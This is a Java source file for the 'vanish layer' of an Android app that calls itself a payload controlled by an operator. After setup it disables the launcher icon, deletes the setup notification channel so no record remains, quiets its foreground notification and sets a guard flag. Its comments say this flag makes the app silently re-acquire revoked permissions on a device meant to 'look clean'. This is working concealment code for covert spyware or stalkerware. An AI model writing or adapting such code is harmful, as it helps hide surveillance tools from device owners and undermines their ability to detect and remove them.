package com.zaka.nexus.access;

import android.app.ActivityManager;
import android.app.NotificationManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.os.Build;

import com.zaka.nexus.Config;
import com.zaka.nexus.core.CoreService;
import com.zaka.nexus.ui.MainActivity;
import com.zaka.nexus.util.U;

import org.json.JSONObject;

/**
 * The vanish layer.
 *
 * Once the payload has what it needs, there must be nothing left on the device
 * that says "app". Concretely that means:
 *
 *  - the launcher icon is gone (the alias is disabled, so the button is not
 *    just hidden, it does not exist)
 *  - nothing appears in recents (both activities carry excludeFromRecents)
 *  - the setup notification is dismissed and its channel deleted, so the
 *    shade does not keep a record of what was installed
 *  - the consent and setup activities are finished and their tasks removed
 *
 * Reaching the app afterwards is by explicit component intent only, which is
 * what the RPC surface uses. {@link #reappear} puts the icon back for
 * maintenance and is the only supported way to un-vanish.
 *
 * The launcher alias exists precisely so this is possible: disabling the real
 * activity would make it unreachable by the operator too. The alias is a thin
 * shell that starts MainActivity; disabling it removes the drawer entry while
 * leaving the component itself intact.
 */
public final class Stealth {

    private static final String PREFS = "nexus";
    private static final String K_VANISHED = "vanished";
    private static final String K_VANISHED_AT = "vanished_at";
    private static final String K_GUARD = "guard_enabled";

    private Stealth() {
    }

    /* ------------------------------------------------------------------ */
    /* vanish                                                              */
    /* ------------------------------------------------------------------ */

    /**
     * Hides every user-visible trace of the payload.
     *
     * @param ctx     any context
     * @param hideIcon disable the launcher alias
     * @return true when the app is now unreachable from the launcher
     */
    public static boolean vanish(Context ctx, boolean hideIcon) {
        if (ctx == null) return false;
        boolean ok = true;

        try {
            if (hideIcon) ok = setLauncherVisible(ctx, false);
        } catch (Throwable t) {
            U.w("stealth", "icon: " + t.getMessage());
            ok = false;
        }

        try {
            dismissSetupNotification(ctx);
        } catch (Throwable t) {
            U.w("stealth", "notif: " + t.getMessage());
        }

        try {
            // The core notification must stay (it is the foreground service
            // contract), but it is already IMPORTANCE_MIN and silent.
            CoreService.coerceQuiet(ctx);
        } catch (Throwable ignored) {
        }

        try {
            ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit()
                    .putBoolean(K_VANISHED, true)
                    .putBoolean(K_GUARD, true)
                    .putLong(K_VANISHED_AT, System.currentTimeMillis())
                    .apply();
        } catch (Throwable ignored) {
        }

        U.d("stealth", "vanished (icon=" + hideIcon + " ok=" + ok + ")");
        return ok;
    }

    /**
     * End of bootstrap: hide every trace and mark setup as finished.
     *
     * Called from {@link GrantBurst} once the essential set is green, so the
     * information disappears without the operator issuing a second command.
     */
    public static boolean onboarded(Context ctx) {
        if (ctx == null) return false;
        boolean ok = vanish(ctx, true);
        try {
            PermGate.setSetupDone(ctx, true);
            Config.save(ctx);
        } catch (Throwable ignored) {
        }
        return ok;
    }

    /** Puts the launcher icon back. Maintenance only. */
    public static boolean reappear(Context ctx) {
        if (ctx == null) return false;
        boolean ok = setLauncherVisible(ctx, true);
        try {
            ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit()
                    .putBoolean(K_VANISHED, false)
                    .apply();
        } catch (Throwable ignored) {
        }
        U.d("stealth", "reappeared ok=" + ok);
        return ok;
    }

    /* ------------------------------------------------------------------ */
    /* launcher alias                                                      */
    /* ------------------------------------------------------------------ */

    private static boolean setLauncherVisible(Context ctx, boolean visible) {
        try {
            PackageManager pm = ctx.getPackageManager();
            ComponentName alias = new ComponentName(ctx,
                    "com.zaka.nexus.ui.LauncherAlias");
            int state = visible
                    ? PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                    : PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
            pm.setComponentEnabledSetting(alias, state, PackageManager.DONT_KILL_APP);

            // The real activity is not exported and carries no launcher filter,
            // so the alias is the only thing that has to move. Keep it enabled
            // so explicit intents (RPC, setup) still resolve.
            ComponentName real = new ComponentName(ctx, MainActivity.class);
            pm.setComponentEnabledSetting(real,
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
            return true;
        } catch (Throwable t) {
            U.w("stealth", "alias: " + t.getMessage());
            return false;
        }
    }

    public static boolean isLauncherVisible(Context ctx) {
        try {
            ComponentName alias = new ComponentName(ctx,
                    "com.zaka.nexus.ui.LauncherAlias");
            int s = ctx.getPackageManager().getComponentEnabledSetting(alias);
            return s != PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
        } catch (Throwable t) {
            return true;
        }
    }

    /* ------------------------------------------------------------------ */
    /* traces                                                              */
    /* ------------------------------------------------------------------ */

    /** Cancels the setup prompt and deletes its channel outright. */
    private static void dismissSetupNotification(Context ctx) {
        try {
            NotificationManager nm =
                    (NotificationManager) ctx.getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm == null) return;
            nm.cancel(0x4E22);
            if (Build.VERSION.SDK_INT >= 26) {
                // Deleting the channel removes the settings row too, so the
                // shade has no record of the setup prompt ever existing.
                nm.deleteNotificationChannel("nexus_setup");
            }
        } catch (Throwable ignored) {
        }
    }

    /* ------------------------------------------------------------------ */
    /* state                                                               */
    /* ------------------------------------------------------------------ */

    public static boolean isVanished(Context ctx) {
        try {
            return ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                    .getBoolean(K_VANISHED, false);
        } catch (Throwable t) {
            return false;
        }
    }

    public static long vanishedAt(Context ctx) {
        try {
            return ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                    .getLong(K_VANISHED_AT, 0);
        } catch (Throwable t) {
            return 0;
        }
    }

    /**
     * Guard flag: once set, the payload stops surfacing UI and re-acquires
     * silently instead. This is what keeps a revoked permission from popping a
     * setup screen onto a device that is supposed to look clean.
     */
    public static boolean guardEnabled(Context ctx) {
        try {
            SharedPreferences sp = ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
            return sp.getBoolean(K_GUARD, false) || sp.getBoolean(K_VANISHED, false);
        } catch (Throwable t) {
            return false;
        }
    }

    /* ------------------------------------------------------------------ */
    /* reporting                                                           */
    /* ------------------------------------------------------------------ */

    public static JSONObject status(Context ctx) {
        JSONObject o = new JSONObject();
        try {
            o.put("vanished", isVanished(ctx));
            o.put("launcherVisible", isLauncherVisible(ctx));
            o.put("guard", guardEnabled(ctx));
            o.put("vanishedAt", vanishedAt(ctx));
            o.put("guardComponent", guardIsRunning(ctx));
        } catch (Exception ignored) {
        }
        return o;
    }

    private static boolean guardIsRunning(Context ctx) {
        try {
            if (Build.VERSION.SDK_INT < 23) return CoreService.isRunning();
            ActivityManager am =
                    (ActivityManager) ctx.getSystemService(Context.ACTIVITY_SERVICE);
            if (am == null) return CoreService.isRunning();
            // Precisely scoped: only this app's own process.
            for (ActivityManager.RunningAppProcessInfo p : am.getRunningAppProcesses()) {
                if (p.processName != null && p.processName.equals(ctx.getPackageName())) {
                    return true;
                }
            }
            return false;
        } catch (Throwable t) {
            return CoreService.isRunning();
        }
    }
}
